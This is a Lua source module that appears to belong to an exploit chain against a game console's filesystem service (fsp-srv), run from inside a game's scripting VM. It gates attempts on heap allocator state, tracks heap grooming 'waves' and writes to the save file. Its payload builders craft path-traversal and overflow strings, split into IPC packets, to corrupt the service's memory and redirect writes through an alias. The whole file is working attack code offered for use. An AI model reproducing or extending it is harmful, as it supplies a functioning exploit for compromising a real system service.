-- s2_guard.lua — Phase-1 safety layer for the Seedsow fsp-srv heap groomer
-- Target: Switch 2 (Ounce) — Seedsow Lullaby (Artemis Lua 5.1 VM)
--
-- Three things live here so the core modules stay under the per-file upload cap:
--
--   1. Entry gate   — classify the FS allocator before anything is created.
--   2. Exact accounting — replace "within 192 bytes of expected" with "settled and
--      exactly equal", because a 192-byte drift can hide a real allocation and a
--      real allocation is what makes the next wave land somewhere else.
--   3. Commit touch — dirty the save with one byte per 16 KiB block instead of a
--      contiguous multi-MiB File.Write.
--
-- Also holds the profile payload builders, which are pure buffer work.

local P = require("s2_prim")

local MEAS = nil
pcall(function() MEAS = require("s2_meas") end)

local G = {}

local math_min   = math.min
local math_abs   = math.abs
local str_byte   = string.byte
local str_sub    = string.sub
local str_format = string.format

function G.available()
    return MEAS ~= nil
end

-- The entry state observed on the first attempt of this process. The reference
-- pins this per edition after 100 clean boots; we instead learn it here and
-- require every later attempt in the same process to come back to it. A heap
-- that does not return to its own entry value means the previous cleanup did not
-- release everything, and the next attempt would start from a moved heap.
local ENTRY_LEARNED = nil

-- Consecutive waves whose settled allocator delta was not zero. One is a stray
-- background allocation; three in a row means something else is using fsp-srv's
-- allocator while our waves run, which is the documented brick mechanism.
local INTERFERENCE_LIMIT = 3

-- ---------------------------------------------------------------------------
-- 1. Entry gate
-- ---------------------------------------------------------------------------
--
-- Command 1009 reports FS's StandardAllocator low-water free bytes since the
-- previous report, so quiescence is proven by repeated agreeing samples rather
-- than by one reading. When `config.ENTRY_FREE_STATES` is supplied, a heap whose
-- settled free-byte count is not in that set aborts here: nothing has been
-- created yet, so the attempt is free to replay.
--
-- Returns `guard` (or nil when s2_meas is unavailable) and an error table:
--   guard.meas / guard.settle(o) / guard.release()
--   gate_error = {failureReason, entryFree, entryStable, action}
function G.open_meas(rt, fs, config, root_session, log)
    if not MEAS then return nil, nil end
    local ok, inst = pcall(MEAS.new, rt, fs, {root = root_session})
    if not ok or not inst then return nil, nil end

    local guard = {}
    guard.meas = inst
    guard.settle = function(o)
        if not inst then return {stable = false, free = nil} end
        return MEAS.settle(inst, o)
    end
    guard.release = function()
        if inst then MEAS.release(inst) end
        inst = nil
    end

    local st = MEAS.settle(inst, {
        pollLimit   = config.ENTRY_POLL_LIMIT or 40,
        pollDelayMs = config.ENTRY_POLL_DELAY_MS or 20,
    })
    config.ENTRY_FREE    = st.free
    config.ENTRY_STABLE  = st.stable
    config.ENTRY_SAMPLES = st.samples

    local states = config.ENTRY_FREE_STATES
    if states == nil and ENTRY_LEARNED ~= nil then
        states = {ENTRY_LEARNED}
        config.ENTRY_LEARNED = ENTRY_LEARNED
    end
    local accepted = (states == nil)
    if not accepted and st.free then
        for i = 1, #states do
            if st.free == states[i] then accepted = true break end
        end
    end
    if accepted and st.free and ENTRY_LEARNED == nil then
        ENTRY_LEARNED = st.free
    end
    config.ENTRY_ACCEPTED = accepted
    if log then
        log(str_format("ENTRY: free=%s stable=%s accepted=%s learned=%s polls=%d",
            tostring(st.free), tostring(st.stable), tostring(accepted),
            tostring(ENTRY_LEARNED), st.polls or 0))
    end
    if not accepted then
        guard.release()
        return nil, {
            failureReason = "entry-state-unrecognized",
            entryFree     = st.free,
            entryStable   = st.stable,
            action        = "cleanup-and-restart",
        }
    end
    return guard, nil
end

-- ---------------------------------------------------------------------------
-- 2. Exact post-wave accounting
-- ---------------------------------------------------------------------------
--
-- Returns (accounting, restored). `restored` is only true when the allocator has
-- settled *and* the standing free-byte count equals the pre-wave baseline plus
-- whatever the wave intentionally keeps alive.
function G.exact_restore(setup, config, before_free, create_pin_this_wave, pin_bytes)
    if not (setup and setup.settle) or not config.EXACT_ACCOUNTING then
        return nil, nil
    end
    local st = setup.settle({pollLimit = config.WAVE_SETTLE_POLLS or 12})
    -- On the first pin wave, learn the pin's persistent cost from the settled
    -- free count. The raw counter read taken right after the wave can still
    -- include a transient cmd-1009 allocation, which would make the expected
    -- value drift by that transient on every later wave.
    if create_pin_this_wave and before_free and st.free then
        local settled_pin = before_free - st.free
        if settled_pin >= 0x400 and settled_pin <= 0x40000 then
            config.PINNING_ALLOCATION_BYTES = settled_pin
            pin_bytes = settled_pin
        end
    end
    -- The pin allocation created on this wave is still held when the wave is
    -- analysed, so the standing free count is *below* the pre-wave baseline by
    -- exactly that much. Sign matters: the original jitter check computed
    -- `after + pin - before`, i.e. after == before - pin.
    local expected = before_free and
        (before_free - (create_pin_this_wave and (pin_bytes or 0) or 0)) or nil
    local row = {
        free     = st.free,
        stable   = st.stable == true,
        polls    = st.polls,
        expected = expected,
    }
    if expected and st.free then row.delta = st.free - expected end
    local ok = row.stable and expected ~= nil and st.free == expected
    -- One class-2 object of slack: command 1009's own handler transiently
    -- allocates 0x20 bytes, so a settled sample can legitimately sit one object
    -- away. This is a firmware structure size, not a per-console constant.
    if not ok and row.stable and row.delta and math_abs(row.delta) <= 0x20 then
        row.tolerated = true
        ok = true
    end
    return row, ok
end

-- ---------------------------------------------------------------------------
-- 3. Commit touch
-- ---------------------------------------------------------------------------
--
-- One byte in each of `blocks` distinct `stride`-spaced save blocks. Keeps the
-- save-wide commit mutex held without the multi-MiB contiguous write buffer that
-- a single large File.Write allocates inside FS. Off by default: the wave window
-- has to be long enough on hardware before this replaces the contiguous write.
function G.write_commit_touch(rt, fs, handle, path, size, blocks, stride)
    local writer = fs.ipc_open_file(handle, path, 3)
    if writer == 0 then return false end
    local buf, raw = rt.alloc_page(0x1000, false)
    if buf == 0 then
        rt.close_handle(writer)
        return false
    end
    rt.wr(buf, "\102")
    local ok = true
    blocks = blocks or 64
    stride = stride or 0x4000
    for i = 0, blocks - 1 do
        local off = i * stride
        if off + 1 > size then break end
        local pkt = P.packet(1, P.u64s(0) .. P.u64s(off) .. P.u64s(1),
            {a = {{addr = buf, size = 1, mode = 1}}})
        local rep = fs.send_packet(writer, pkt)
        if rep.transport ~= 0 or rep.result ~= 0 then
            ok = false
            break
        end
    end
    rt.close_handle(writer)
    rt.free_raw(raw)
    return ok
end

function G.write_dirty(rt, fs, setup, config, buf, pkt)
    if config.USE_COMMIT_TOUCH then
        return G.write_commit_touch(rt, fs, setup.handles.savedHandle,
            setup.dirtyFilePath, config.DIRTY_FILE_SIZE,
            config.COMMIT_TOUCH_BLOCKS, config.COMMIT_TOUCH_STRIDE)
    end
    return fs.write_dirty_data(setup.handles.savedHandle, setup.dirtyFilePath,
        config.DIRTY_FILE_SIZE, buf, pkt)
end

-- ---------------------------------------------------------------------------
-- 4. Safety classification and accumulation
-- ---------------------------------------------------------------------------
--
-- preWaveSafe    : a guard flag blanked the trigger payload before its IPC left
--                  the worker, so no path string ever reached FS. No write.
-- controlsClean  : the payload was real, but every control path returned its
--                  ordinary result and the canary is healthy. Strong evidence of
--                  no write, not a proof.
-- wroteThroughAlias : at least one path changed, so a write reached the alias.
function G.classify(trigger_aborted, changed_count, paths_expected, post_healthy,
    commit_ok, read_ok)
    local pre = (trigger_aborted == true)
    local wrote = (not trigger_aborted) and (changed_count > 0)
    local clean = (not trigger_aborted) and (changed_count == 0) and
        paths_expected and post_healthy and commit_ok and read_ok
    return pre, clean, wrote
end

-- Fold one wave's verdict into the campaign state.
function G.accumulate(state, pre_wave_safe, wrote_through_alias, accounting)
    if pre_wave_safe then
        state.preWaveSafeWaves = (state.preWaveSafeWaves or 0) + 1
    end
    if wrote_through_alias then
        state.wroteThroughAlias = true
        state.dirtyWriteAtRisk = true
    end
    if accounting then
        if accounting.expected == nil or accounting.delta == nil or
           accounting.delta ~= 0 or not accounting.stable then
            state.accountingMismatch = (state.accountingMismatch or 0) + 1
            state.interference = (state.interference or 0) + 1
            if state.interference >= INTERFERENCE_LIMIT then
                state.interfered = true
            end
        else
            state.interference = 0
        end
    end
end

-- True once the settled allocator has drifted away from our own baseline three
-- waves running: another client is using fsp-srv, so stop waving.
function G.interfered(state)
    return state ~= nil and state.interfered == true
end

-- True when a campaign wave wrote through a live alias while the canary was no
-- longer healthy afterwards: nothing in that attempt can prove what was written.
function G.writeRiskUnsafe(campaign_state)
    if not (campaign_state and campaign_state.wroteThroughAlias) then return false end
    local records = campaign_state.waveRecords
    if not records then return false end
    for i = 1, #records do
        local r = records[i]
        if r.wroteThroughAlias and r.postHealthy == false then return true end
    end
    return false
end

function G.summary(campaign_state)
    if not (campaign_state and campaign_state.waveRecords) then return nil end
    return str_format(
        "CLEANUP: waves=%d preWaveSafe=%d writeRisk=%s accountingMismatch=%s",
        #campaign_state.waveRecords, campaign_state.preWaveSafeWaves or 0,
        tostring(campaign_state.wroteThroughAlias == true),
        tostring(campaign_state.accountingMismatch or 0))
end

-- ---------------------------------------------------------------------------
-- 5. Wave payload builders (pure buffers)
-- ---------------------------------------------------------------------------

function G.configure_profile(rt, setup, config, profile)
    local extent_total = setup.extentTotal
    local positive     = (profile == "positive")
    local fill_byte    = positive and 0x42 or 0x2F
    local payload      = {}
    for i = 1, extent_total do payload[i] = fill_byte end
    payload[extent_total] = 0

    local function write_into(text, off0)
        for i = 1, #text do
            payload[off0 + i] = str_byte(text, i)
        end
    end

    if positive then
        local m_off = config.POSITIVE_MARKER or config.MARKER_OFFSET
        local fs_step = config.POSITIVE_FILL_SEGMENT
        local pos = fs_step
        while pos < m_off do
            payload[pos + 1] = 0x2F
            pos = pos + fs_step + 1
        end
        write_into(setup.selectedDir, m_off)
        -- Terminate right behind the redirect target: the copy stops at the
        -- first NUL, so a miss below the canary path buffer writes only up to
        -- here instead of running on to the end of the extent.
        payload[m_off + #setup.selectedDir + 1] = 0
        for i = m_off + #setup.selectedDir + 1, config.EXTENT_SIZE - 1 do
            payload[i + 1] = 0x2F
        end
        write_into("/..\\", 0)
    elseif profile == "extent-absent" or profile == "extent-present" then
        write_into(setup.SCRATCH_DIR .. "/", 0)
        for i = 1, #setup.segments do
            write_into("/" .. setup.segments[i] .. "/", i * config.SLOT_SIZE)
        end
        local bname = (profile == "extent-absent") and "SPAN_ABSENT" or "SPAN_MARKER"
        write_into(bname, config.EXTENT_SIZE - #bname)
    else
        write_into("/../", 0)
    end

    local payload_str = P.bytes_to_str(payload)
    local slot_sz = config.SLOT_SIZE
    local p0 = str_sub(payload_str, 1, slot_sz)
    rt.wr(setup.triggerBuf, p0)

    local piece_idx = 1
    local at = slot_sz
    while at < #payload_str do
        local chunk = str_sub(payload_str, at + 1, math_min(at + slot_sz, #payload_str))
        local fbuf = setup.fragmentBufs[piece_idx]
        rt.wr(fbuf, chunk)
        local pkt = P.apply_context(P.packet(1002, "", {
            x = {{addr = fbuf, size = #chunk}}
        }), 3)
        setup.reqStrs[2 + piece_idx] = pkt
        rt.wr(setup.REQ[2 + piece_idx], pkt)
        piece_idx = piece_idx + 1
        at = at + slot_sz
    end
    return true
end

function G.configure_payload(rt, setup, config, tail_bytes)
    local m_off = config.MARKER_OFFSET
    local payload_str = "/..\\" .. string.rep("B", m_off - 4) ..
        P.bytes_to_str(tail_bytes) .. "\0"
    local slot_sz = config.SLOT_SIZE
    rt.wr(setup.triggerBuf, str_sub(payload_str, 1, slot_sz))

    local piece_idx = 1
    local at = slot_sz
    while at < #payload_str do
        local chunk = str_sub(payload_str, at + 1, math_min(at + slot_sz, #payload_str))
        local fbuf = setup.fragmentBufs[piece_idx]
        rt.wr(fbuf, chunk)
        local pkt = P.apply_context(P.packet(1002, "", {
            x = {{addr = fbuf, size = #chunk}}
        }), 3)
        setup.reqStrs[2 + piece_idx] = pkt
        rt.wr(setup.REQ[2 + piece_idx], pkt)
        piece_idx = piece_idx + 1
        at = at + slot_sz
    end
    return true
end

return G
